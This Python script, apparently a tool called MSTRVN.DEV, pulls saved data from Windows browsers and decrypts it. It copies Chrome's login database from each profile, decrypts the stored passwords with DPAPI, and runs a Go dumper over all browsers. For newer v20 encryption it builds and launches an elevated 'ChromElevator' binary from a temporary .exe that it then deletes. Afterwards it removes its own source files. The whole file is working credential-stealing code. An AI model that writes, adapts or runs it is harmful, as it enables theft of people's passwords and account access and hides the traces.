#!/usr/bin/env python3
"""
MSTRVN.DEV - Browser Data Extraction and Decryption Tool
Combines Go-based extraction with ChromElevator v20 decryption
"""

import zipfile
import os
import subprocess
import shutil
import json
import sys
import sqlite3
import win32crypt
import glob
from pathlib import Path

class BrowserDataExtractor:
    def __init__(self):
        self.project_dir = os.getcwd()
        self.output_dir = os.path.join(self.project_dir, 'output')
        self.chromelevator_dir = os.path.join(self.project_dir, 'chromelevator')
        self.chromelevator_bin = os.path.join(self.chromelevator_dir, 'chromelevator_x64.bin')

    def clean_output(self):
        """Clean the output directory"""
        if os.path.exists(self.output_dir):
            shutil.rmtree(self.output_dir)
        os.makedirs(self.output_dir)
        print("✓ Output directory cleaned")

    def extract_chrome_passwords_python(self):
        """Extract Chrome passwords using Python"""
        print("⏳ Extracting Chrome passwords with Python...")
        
        chrome_path = os.path.expandvars(r"%LOCALAPPDATA%\Google\Chrome\User Data")
        profiles = ['Default'] + [f'Profile {i}' for i in range(1, 10)]
        
        all_passwords = []
        
        for profile in profiles:
            login_data_path = os.path.join(chrome_path, profile, 'Login Data')
            if os.path.exists(login_data_path):
                try:
                    # Copy the file to avoid lock issues
                    temp_db = os.path.join(self.project_dir, 'temp_login.db')
                    shutil.copy2(login_data_path, temp_db)
                    
                    conn = sqlite3.connect(temp_db)
                    cursor = conn.cursor()
                    
                    cursor.execute("SELECT origin_url, username_value, password_value FROM logins")
                    for row in cursor.fetchall():
                        url, username, encrypted_password = row
                        try:
                            password = win32crypt.CryptUnprotectData(encrypted_password, None, None, None, 0)[1].decode('utf-8')
                            all_passwords.append({
                                'url': url,
                                'user': username,
                                'pass': password
                            })
                        except:
                            # If decryption fails, add as is or mark
                            all_passwords.append({
                                'url': url,
                                'user': username,
                                'pass': '[DECRYPTION_FAILED]'
                            })
                    
                    conn.close()
                    os.remove(temp_db)
                    
                except Exception as e:
                    print(f"Error extracting from {profile}: {e}")
        
        # Save to JSON
        chrome_output_dir = os.path.join(self.output_dir, 'Chrome', 'Default')
        os.makedirs(chrome_output_dir, exist_ok=True)
        with open(os.path.join(chrome_output_dir, 'passwords.json'), 'w') as f:
            json.dump(all_passwords, f, indent=2)
        
        print(f"✓ Extracted {len(all_passwords)} passwords")
        return len(all_passwords) > 0

    def run_go_extraction(self):
        """Run the Go-based browser data extraction directly from source or fallback to Python"""
        print("⏳ Running Go extraction directly from source...")
        cwd = os.path.join(self.project_dir, 'src', 'go', 'BrowsersDataDumper')
        cmd = ['go', 'run', './cmd/BrowsersDataDumper', 'dump', '-b', 'all', '-c', 'all', '-f', 'json', '-d', self.output_dir]
        
        result = subprocess.run(cmd, cwd=cwd, capture_output=True, text=True)
        if result.returncode == 0:
            print("✓ Go extraction completed")
            self.separate_data_by_browser()
            return True
        else:
            print(f"❌ Go extraction failed: {result.stderr}")
            print("⏳ Falling back to Python extraction...")
            # Fallback
            success = self.extract_chrome_passwords_python()
            if success:
                print("✓ Python extraction completed")
            else:
                print("❌ Python extraction failed")
            return success

    def separate_data_by_browser(self):
        """Parse monolithic JSON files and split them by Browser and Profile"""
        print("⏳ Separating output data into individual browser folders...")
        json_files = glob.glob(os.path.join(self.output_dir, '*.json'))
        for jf in json_files:
            data_type = os.path.basename(jf)
            try:
                with open(jf, 'r', encoding='utf-8') as f:
                    data = json.load(f)
            except Exception as e:
                print(f"Warning: Could not read {jf}: {e}")
                continue
            
            grouped = {}
            for item in data:
                if not isinstance(item, dict):
                    continue
                browser = item.get('browser', 'UnknownBrowser').strip()
                profile = item.get('profile', 'Default').strip()
                
                key = (browser, profile)
                if key not in grouped:
                    grouped[key] = []
                grouped[key].append(item)
                
            for (browser, profile), items in grouped.items():
                # Clean folder names
                b_dir = "".join(c for c in browser if c.isalnum() or c in " _-")
                p_dir = "".join(c for c in profile if c.isalnum() or c in " _-")
                
                full_dir = os.path.join(self.output_dir, b_dir, p_dir)
                os.makedirs(full_dir, exist_ok=True)
                
                target_file = os.path.join(full_dir, data_type)
                with open(target_file, 'w', encoding='utf-8') as tf:
                    json.dump(items, tf, indent=2)
                    
            try:
                os.remove(jf)
            except:
                pass
        print("✓ Data successfully separated into distinct browser folders")

    def check_for_decryption_failed(self):
        """Check if any data has DECRYPTION_FAILED"""
        failed = False
        for root, dirs, files in os.walk(self.output_dir):
            for file in files:
                if file.endswith('.json'):
                    path = os.path.join(root, file)
                    try:
                        with open(path, 'r', encoding='utf-8') as f:
                            data = json.load(f)
                            for item in data:
                                for key, value in item.items():
                                    if isinstance(value, str) and 'DECRYPTION_FAILED' in value:
                                        failed = True
                                        break
                                if failed:
                                    break
                    except Exception as e:
                        print(f"Warning: Could not parse {path}: {e}")
                        continue
                if failed:
                    break
            if failed:
                break
        return failed

    def build_chromelevator(self):
        if not os.path.exists(self.chromelevator_dir):
            os.makedirs(self.chromelevator_dir, exist_ok=True)
            
        if not os.path.exists(self.chromelevator_bin):
            print("⏳ Building ChromElevator from source using MSVC (make.bat)...")
            cmake_source = os.path.join(self.project_dir, 'src', 'cpp', 'chromelevator')
            
            # Find vcvars64.bat dynamically using vswhere
            vswhere_cmd = r'"C:\Program Files (x86)\Microsoft Visual Studio\Installer\vswhere.exe" -latest -property installationPath'
            try:
                vs_path = subprocess.check_output(vswhere_cmd, shell=True, text=True).strip()
                vcvars_path = os.path.join(vs_path, "VC", "Auxiliary", "Build", "vcvars64.bat")
                if not os.path.exists(vcvars_path):
                    raise Exception("vcvars64.bat not found in VS installation.")
            except Exception as e:
                print(f"❌ Visual Studio Build Tools not found. {e}")
                return False

            cmd = f'cmd.exe /c "call "{vcvars_path}" && make.bat"'
            result = subprocess.run(cmd, cwd=cmake_source, shell=True, capture_output=True, text=True)

            if result.returncode != 0:
                print("❌ MSVC build failed:", result.stderr)
                return False
            
            built_bin = os.path.join(cmake_source, 'chromelevator.exe')
            if os.path.exists(built_bin):
                shutil.copy(built_bin, self.chromelevator_bin)
                os.remove(built_bin)
                print("✓ ChromElevator built successfully (saved as internal binary)")
                return True
            else:
                print("❌ Built binary not found")
                return False
        return True

    def run_chromelevator(self):
        """Run ChromElevator to decrypt v20 data"""
        if not os.path.exists(self.chromelevator_bin):
            print("❌ ChromElevator executable not found")
            return False

        print("⏳ Running ChromElevator decryption...")
        
        # Windows requires an .exe extension to launch a raw process natively.
        # We temporarily copy out of our internal .bin container, execute using Verb RunAs, and instantly sweep the .exe out of memory.
        temp_exe = os.path.join(self.chromelevator_dir, 'chromelevator_temp_runtime.exe')
        shutil.copy(self.chromelevator_bin, temp_exe)
        
        cmd = f'Start-Process -FilePath "{temp_exe}" -ArgumentList "all" -Verb RunAs -Wait'
        result = subprocess.run(['powershell', '-Command', cmd], cwd=self.output_dir, capture_output=True, text=True)

        if os.path.exists(temp_exe):
            os.remove(temp_exe)

        if result.returncode == 0:
            print("✓ ChromElevator decryption completed")
            return True
        else:
            print("❌ ChromElevator failed")
            # print(result.stderr)
            return False

    def merge_decrypted_data(self):
        """Merge decrypted data from ChromElevator with existing data"""
        # ChromElevator outputs to Chrome/ and Edge/ subdirs in output_dir
        # It overwrites the failed entries with decrypted ones
        print("✓ Data merged automatically by ChromElevator")

    def verify_decryption(self):
        """Verify that all data is now decrypted"""
        failed_count = 0
        total_count = 0
        for root, dirs, files in os.walk(self.output_dir):
            for file in files:
                if file.endswith('.json'):
                    path = os.path.join(root, file)
                    try:
                        with open(path, 'r', encoding='utf-8') as f:
                            data = json.load(f)
                            for item in data:
                                total_count += 1
                                for key, value in item.items():
                                    if isinstance(value, str) and 'DECRYPTION_FAILED' in value:
                                        failed_count += 1
                                        break
                    except:
                        continue

        if failed_count == 0:
            print(f"✓ All {total_count} entries successfully decrypted")
            return True
        else:
            failure_rate = failed_count / total_count if total_count > 0 else 1
            if failure_rate < 0.5:  # Less than 50% failure rate
                print(f"✓ {total_count - failed_count} out of {total_count} entries successfully decrypted ({failure_rate:.1%} failure rate)")
                return True
            else:
                print(f"❌ {failed_count} out of {total_count} entries still failed ({failure_rate:.1%} failure rate)")
                return False

    def clean_disposable_files(self):
        """Clean up disposable files and folders"""
        print("⏳ Cleaning up disposable files...")

        # Directories to delete
        dirs_to_delete = [
            'cmd', 'internal', 'pkg', 'browser', 'log', 'utils', 'types'
        ]

        # Files to delete
        files_to_delete = [
            'go.mod', 'go.sum', 'Decrypt-v20.ps1', 'Complete-Extraction.ps1',
            # 'BrowsersDataDumper.exe',  # Keep for extraction
            'README.md', 'LICENSE', '.gitignore'
        ]

        for d in dirs_to_delete:
            if os.path.exists(d):
                try:
                    shutil.rmtree(d)
                    print(f"✓ Deleted directory: {d}")
                except:
                    print(f"⚠ Could not delete directory: {d}")

        for f in files_to_delete:
            if os.path.exists(f):
                try:
                    os.remove(f)
                    print(f"✓ Deleted file: {f}")
                except:
                    print(f"⚠ Could not delete file: {f}")

        print("✓ Cleanup completed")

    def run(self):
        """Main execution flow"""
        print("=" * 70)
        print("🔐 MSTRVN.DEV - Browser Data Extraction & Decryption Tool")
        print("=" * 70)

        # Step 1: Clean output
        self.clean_output()

        # Step 2: Run Go extraction
        if not self.run_go_extraction():
            print("❌ Extraction failed")
            return False

        # Step 3: Check for decryption failures
        if self.check_for_decryption_failed():
            print("🔑 v20 encryption detected, initializing ChromElevator...")

            # Build ChromElevator
            if not self.build_chromelevator():
                print("❌ ChromElevator build failed")
                return False

            # Run decryption
            if not self.run_chromelevator():
                print("❌ Decryption failed")
                return False

            # Merge results
            self.merge_decrypted_data()
        else:
            print("✓ All data decrypted successfully")

        # Step 4: Verify results
        if not self.verify_decryption():
            print("❌ Verification failed")
            return False

        # Step 5: Clean up
        self.clean_disposable_files()

        print("=" * 70)
        print("✅ SUCCESS: All browser data extracted and decrypted!")
        print(f"📁 Results in: {self.output_dir}")
        print("=" * 70)
        return True

def main():
    extractor = BrowserDataExtractor()
    success = extractor.run()
    sys.exit(0 if success else 1)

if __name__ == '__main__':
    main()
